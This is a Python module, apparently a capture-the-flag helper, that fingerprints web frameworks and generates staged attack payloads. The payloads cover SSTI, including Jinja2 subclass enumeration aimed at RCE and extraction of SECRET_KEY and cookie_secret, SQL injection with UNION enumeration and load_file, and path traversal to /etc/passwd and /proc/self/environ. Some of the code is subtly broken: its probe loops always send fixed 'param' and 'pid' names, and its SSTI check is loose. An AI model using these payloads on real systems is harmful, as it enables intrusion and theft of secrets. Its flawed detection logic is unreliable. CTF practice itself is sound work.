"""Web exploitation oracle: classify HTTP responses and suggest targeted probes.

v0.8.0: replaces blind fuzzing with response-driven convergence.
3 standard probes → framework ID → 3 adaptive payloads → done.

Pure stdlib: urllib + re + json. No external deps.
"""
import json
import re
import urllib.error
import urllib.request

# --- Framework fingerprints ---
# Each fingerprint: (name, header_patterns, body_patterns, cookie_patterns)
_FRAMEWORKS = [
    {
        "name": "tornado",
        "headers": [r"Server:\s*Tornado", r"X-Tornado-Version"],
        "body": [r"Tornado", r"__Handler__", r"render.*template"],
        "cookies": [r" tornado_"],
    },
    {
        "name": "flask",
        "headers": [r"Server:\s*Werkzeug", r"X-Processed-Time"],
        "body": [r"Flask", r"werkzeug", r"jinja2"],
        "cookies": [r" session="],
    },
    {
        "name": "django",
        "headers": [r"Server:\s*Django"],
        "body": [r"Django", r"csrfmiddlewaretoken"],
        "cookies": [r"csrftoken="],
    },
    {
        "name": "express",
        "headers": [r"X-Powered-By:\s*Express", r"x-request-id"],
        "body": [r"Express", r"ejs", r"pug"],
        "cookies": [],
    },
    {
        "name": "spring",
        "headers": [r"X-Application-Context"],
        "body": [r"Whitelabel Error", r"Spring"],
        "cookies": [],
    },
]

# --- SSTI probes ---
_SSTI_PROBES = [
    "{{7*7}}",
    "${7*7}",
    "<%= 7*7 %>",
    "#{7*7}",
    "*{7*7}",
]

# --- SQLi probes ---
_SQLI_PROBES = [
    "1'",
    "1\"",
    "1 OR 1=1",
    "1' AND '1'='1",
]

# --- Path traversal probes ---
_TRAVERSAL_PROBES = [
    "/../../etc/passwd",
    "/..\\..\\etc\\passwd",
    "/....//....//etc/passwd",
]


def _fetch(url, timeout=10):
    """Fetch a URL and return (status, headers, body)."""
    req = urllib.request.Request(url, headers={
        "User-Agent": "CTFPilot-WebOracle/0.1",
        "Accept": "text/html,application/json,*/*",
    })
    try:
        with urllib.request.urlopen(req, timeout=timeout) as resp:
            body = resp.read(8192).decode("utf-8", errors="replace")
            return resp.getcode(), dict(resp.headers), body
    except urllib.error.HTTPError as e:
        body = ""
        try:
            body = e.read(8192).decode("utf-8", errors="replace")
        except Exception:
            pass
        return e.code, dict(e.headers or {}), body
    except Exception:
        return 0, {}, ""


def _match_frameworks(status, headers, body):
    """Match known frameworks from response headers/body/cookies."""
    found = []
    header_str = " ".join("%s: %s" % (k, v) for k, v in headers.items())
    body_lower = body.lower() if body else ""
    cookie_str = headers.get("Set-Cookie", "") or headers.get("set-cookie", "")

    for fw in _FRAMEWORKS:
        score = 0
        for pat in fw["headers"]:
            if re.search(pat, header_str, re.I):
                score += 2
        for pat in fw["body"]:
            if re.search(pat, body_lower, re.I):
                score += 1
        for pat in fw["cookies"]:
            if re.search(pat, cookie_str, re.I):
                score += 1
        if score >= 2:
            found.append({"framework": fw["name"], "score": score})
    found.sort(key=lambda x: -x["score"])
    return found


def _detect_ssti(status, headers, body):
    """Detect SSTI from response. Check if {{7*7}} rendered as 49."""
    if not body:
        return {"detected": False}
    # If the probe payload appears literally, no SSTI
    if "{{7*7}}" in body or "${7*7}" in body:
        return {"detected": False, "reason": "payload echoed literally"}
    # If 49 appears where the probe was, SSTI confirmed
    if "49" in body and ("{{" in body or "${" in body):
        return {"detected": True, "engine": "template"}
    # Error-based detection
    error_patterns = [
        (r"jinja2.*error", "jinja2"),
        (r"tornado.*template", "tornado"),
        (r" TemplateSyntaxError", "jinja2"),
        (r"UndefinedError", "jinja2"),
    ]
    for pat, engine in error_patterns:
        if re.search(pat, body, re.I):
            return {"detected": True, "engine": engine, "error_based": True}
    return {"detected": False}


def _detect_sqli(status, headers, body):
    """Detect SQLi from response."""
    if status == 500:
        sql_errors = [
            r"sql", r"mysql", r"syntax error", r"sqlite",
            r"unclosed", r"quotes", r"ODBC",
        ]
        for pat in sql_errors:
            if re.search(pat, body, re.I):
                return {"detected": True, "db": "unknown"}
    if "error" in body.lower() and ("query" in body.lower() or "sql" in body.lower()):
        return {"detected": True, "db": "unknown"}
    return {"detected": False}


def probe_framework(base_url, timeout=10):
    """Send 3 standard probes in sequence, classify responses.

    Returns:
      {
        "framework": [{"framework": "tornado", "score": 3}],
        "ssti": {"detected": true, "engine": "tornado"},
        "sqli": {"detected": false},
        "target": base_url,
        "probes_sent": 3,
      }
    """
    results = {"framework": [], "ssti": {"detected": False},
               "sqli": {"detected": False}, "target": base_url,
               "probes_sent": 0}

    # Probe 1: GET / (framework fingerprint)
    status, headers, body = _fetch(base_url, timeout)
    results["probes_sent"] += 1
    if status > 0:
        results["framework"] = _match_frameworks(status, headers, body)
        results["index_status"] = status

    # Probe 2: SSTI probe on common injection points
    ssti_found = False
    for probe in _SSTI_PROBES[:2]:  # Try 2 SSTI probes
        for param in ["name", "q", "search", "template", "page"]:
            sep = "&" if "?" in base_url else "?"
            url = "%s%sparam=%s" % (base_url, sep, probe)
            s, h, b = _fetch(url, timeout)
            results["probes_sent"] += 1
            ssti_result = _detect_ssti(s, h, b)
            if ssti_result["detected"]:
                results["ssti"] = ssti_result
                ssti_found = True
                break
        if ssti_found:
            break

    # Probe 3: SQLi probe
    for probe in _SQLI_PROBES[:1]:
        for param in ["id", "page", "user"]:
            sep = "&" if "?" in base_url else "?"
            url = "%s%spid=%s" % (base_url, sep, probe)
            s, h, b = _fetch(url, timeout)
            results["probes_sent"] += 1
            sqli_result = _detect_sqli(s, h, b)
            if sqli_result["detected"]:
                results["sqli"] = sqli_result
                break

    return results


def generate_payloads(oracle_result, round_num=1):
    """Generate adaptive payloads based on oracle results.

    Round 1: framework-specific payloads.
    Round 2: vulnerability-specific payloads.
    Round 3: exploitation payloads.
    """
    payloads = []
    framework = ""
    if oracle_result.get("framework"):
        framework = oracle_result["framework"][0]["framework"] if oracle_result["framework"] else ""

    if round_num == 1:
        # Framework-specific reconnaissance
        if framework == "tornado":
            payloads = [
                {"type": "ssti", "payload": "{{handler.settings}}",
                 "note": "Tornado: leak handler settings via SSTI"},
                {"type": "ssti", "payload": "{{handler.settings.cookie_secret}}",
                 "note": "Tornado: extract cookie_secret"},
                {"type": "path", "payload": "/file?filename={{handler.settings.cookie_secret}}&filehash=",
                 "note": "Tornado file endpoint: SSTI in filename + bypass filehash"},
            ]
        elif framework == "flask":
            payloads = [
                {"type": "ssti", "payload": "{{config}}",
                 "note": "Flask: leak config via Jinja2 SSTI"},
                {"type": "ssti", "payload": "{{config.SECRET_KEY}}",
                 "note": "Flask: extract SECRET_KEY"},
                {"type": "debug", "payload": "/console",
                 "note": "Flask: try debug console"},
            ]
        elif framework == "django":
            payloads = [
                {"type": "ssti", "payload": "{{settings.SECRET_KEY}}",
                 "note": "Django: extract SECRET_KEY"},
                {"type": "sqli", "payload": "1' UNION SELECT NULL--",
                 "note": "Django: test SQLi"},
                {"type": "path", "payload": "/etc/passwd",
                 "note": "Django: test path traversal"},
            ]
        else:
            payloads = [
                {"type": "ssti", "payload": "{{7*7}}",
                 "note": "Generic SSTI probe"},
                {"type": "sqli", "payload": "1' OR 1=1--",
                 "note": "Generic SQLi probe"},
                {"type": "traversal", "payload": "/../../etc/passwd",
                 "note": "Generic path traversal"},
            ]
    elif round_num == 2:
        # Vulnerability-specific
        if oracle_result.get("ssti", {}).get("detected"):
            engine = oracle_result["ssti"].get("engine", "template")
            if engine == "tornado":
                payloads = [
                    {"type": "exploit", "payload": "{{handler.settings.cookie_secret}}",
                     "note": "Tornado SSTI confirmed: extract cookie_secret for hash bypass"},
                    {"type": "exploit", "payload": "/flllllllllllllag",
                     "note": "Tornado: flag filename is often 'flllllllllllllag'"},
                    {"type": "exploit", "payload": "{{handler.settings.cookie_secret}}{{handler.settings.cookie_secret}}",
                     "note": "Tornado: double cookie_secret for hash collision"},
                ]
            elif engine == "jinja2":
                payloads = [
                    {"type": "exploit", "payload": "{{config.SECRET_KEY}}",
                     "note": "Jinja2 SSTI confirmed: extract SECRET_KEY"},
                    {"type": "exploit", "payload": "{{''.__class__.__mro__[1].__subclasses__()}}",
                     "note": "Jinja2: enumerate classes for RCE"},
                    {"type": "exploit", "payload": "{{config}}",
                     "note": "Jinja2: dump full config"},
                ]
            else:
                payloads = [
                    {"type": "exploit", "payload": "{{7*7}}",
                     "note": "SSTI confirmed: enumerate template variables"},
                    {"type": "exploit", "payload": "{{request.application}}",
                     "note": "SSTI: try request object"},
                ]
        elif oracle_result.get("sqli", {}).get("detected"):
            payloads = [
                {"type": "exploit", "payload": "1' UNION SELECT 1,2,3--",
                 "note": "SQLi confirmed: enumerate columns"},
                {"type": "exploit", "payload": "1' UNION SELECT table_name FROM information_schema.tables--",
                 "note": "SQLi: enumerate tables"},
                {"type": "exploit", "payload": "1'; SELECT load_file('/flag.txt')--",
                 "note": "SQLi: try file read"},
            ]
        else:
            payloads = [
                {"type": "recon", "payload": "/robots.txt",
                 "note": "No injection detected: check robots.txt"},
                {"type": "recon", "payload": "/.git/config",
                 "note": "Check for exposed .git"},
                {"type": "recon", "payload": "/backup.zip",
                 "note": "Check for backup files"},
            ]
    elif round_num >= 3:
        # Final exploitation payloads
        payloads = [
            {"type": "flag_read", "payload": "/flag.txt",
             "note": "Direct flag file read"},
            {"type": "flag_read", "payload": "/flllllllllllllag",
             "note": "Common CTF flag filename"},
            {"type": "flag_read", "payload": "/proc/self/environ",
             "note": "Environment variables (may contain flag)"},
        ]

    return {"round": round_num, "payloads": payloads,
            "framework": framework}


def classify_response(status, headers, body):
    """Classify a single HTTP response for quick triage.

    Returns:
      {"status_class": "success|redirect|error|empty",
       "framework": "tornado|flask|...|unknown",
       "ssti_hint": bool,
       "sqli_hint": bool}
    """
    result = {"status_class": "unknown", "framework": "unknown",
              "ssti_hint": False, "sqli_hint": False}

    if status == 0:
        result["status_class"] = "error"
        return result
    if 200 <= status < 300:
        result["status_class"] = "success"
    elif 300 <= status < 400:
        result["status_class"] = "redirect"
    elif 400 <= status < 600:
        result["status_class"] = "error"

    fws = _match_frameworks(status, headers, body)
    if fws:
        result["framework"] = fws[0]["framework"]

    body_lower = body.lower() if body else ""
    if "49" in body and ("{{" in body or "${" in body):
        result["ssti_hint"] = True
    if status == 500 and re.search(r"sql|syntax|mysql|sqlite", body_lower):
        result["sqli_hint"] = True

    return result
